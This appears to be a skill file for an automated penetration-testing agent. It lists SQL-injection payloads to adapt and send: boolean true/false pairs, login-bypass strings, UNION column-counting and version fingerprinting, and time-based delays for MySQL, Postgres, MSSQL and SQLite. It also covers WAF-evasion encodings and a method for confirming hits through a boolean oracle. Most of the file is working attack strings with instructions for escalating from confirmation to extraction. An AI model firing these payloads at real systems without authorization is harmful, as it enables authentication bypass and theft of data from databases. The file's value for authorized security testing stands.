---
name: sql-injection-payloads
description: Concrete SQL-injection payloads, encodings and WAF bypasses to adapt and send, each tied to the deterministic oracle that confirms it (sql_boolean, boundary_value_accepted)
---

# SQL Injection — Payload Arsenal

Concrete strings to ADAPT to the observed query, not fire blindly. Confirmation is the `sql_boolean` oracle:
send a tautology and a contradiction that differ ONLY in the boolean, and let the oracle decide from the
two real responses — never call it a finding on a single response or an error string alone.

## Key Vulnerabilities

### Boolean-diff pairs (the oracle's input — prefer these)
- Numeric context: `1 AND 1=1` vs `1 AND 1=2`; `1 OR 1=1` vs `1 OR 1=2`
- String context (single quote): `x' AND '1'='1` vs `x' AND '1'='2`
- String context (double quote): `x" AND "1"="1` vs `x" AND "1"="2`
- Comment-terminated: `admin'--` , `admin'#` , `admin'/*` ; terminate the rest of the query
- Parenthesised: `)) OR ((1=1` when the input sits inside `IN (...)` or a function call

### Authentication bypass (login forms)
- `' OR '1'='1' -- ` in the username, any password
- `' OR 1=1 LIMIT 1 -- ` ; `admin' -- ` ; `admin'/*`
- `") OR ("1"="1` when the backend quotes with `"` and wraps in `(...)`

### UNION extraction (only after column count is known)
- Find columns: `' ORDER BY 1-- `, `ORDER BY 2-- `, … until it errors
- `' UNION SELECT NULL-- `, `' UNION SELECT NULL,NULL-- ` until the shape matches
- Fingerprint: `' UNION SELECT @@version,NULL-- ` (MySQL/MSSQL), `||version()` (Postgres), `sqlite_version()`

### Time-based (last resort — noisy, needs the timing gadget)
- MySQL: `1 AND SLEEP(5)` ; `1' AND SLEEP(5)-- `
- Postgres: `1; SELECT pg_sleep(5)-- ` ; MSSQL: `1; WAITFOR DELAY '0:0:5'-- `
- SQLite: `1 AND 1=randomblob(100000000)` (no SLEEP in SQLite)

### Boundary / mass-assignment adjacency
- If a numeric id is injectable, also test `boundary_value_accepted`: `0`, `-1`, a huge value, to see
  whether the query returns another row — a cheaper confirmation than extraction.

## Testing Methodology

1. Classify the context first (numeric vs quoted, how the value is wrapped). The payload that works is the
   one that closes exactly the surrounding syntax; a quote in a numeric context just errors.
2. Build the boolean PAIR for that context and send both through `run_oracle` → `sql_boolean`. The oracle
   confirms only when the true-branch and false-branch responses differ the same way every repeat.
3. If filtered, re-phrase the SAME payload with the waf-bypass skill: inline comments `SE/**/LECT`, case
   `UnIoN`, whitespace swaps (`%09`, `%0a`, `/**/` for space), URL/double-URL encoding of the quote
   (`%27`, `%2527`), not a different attack.
4. Only escalate to UNION/time-based once the boolean oracle has already confirmed injectability — those
   are for extraction, not for proving the bug.

## Validation

The `sql_boolean` oracle is the proof: the true/false boolean pair must produce the same, repeatable difference in the two real responses. A UNION row, an extracted value or a time delay only *rates* an already-confirmed injection; none of them is the confirmation on its own.

## False Positives

- A database error string alone (`SQL syntax...`) proves the input reaches a query, NOT that it is injectable — the boolean pair may still show no difference. Report only after the oracle confirms.
- A page that looks different for `1=1` vs `1=2` for an UNRELATED reason (a search term matching vs not) is not injection; the oracle's control pair guards against this — trust it over eyeballing.
- WAF/error pages that differ by payload length, not by boolean truth, are noise.
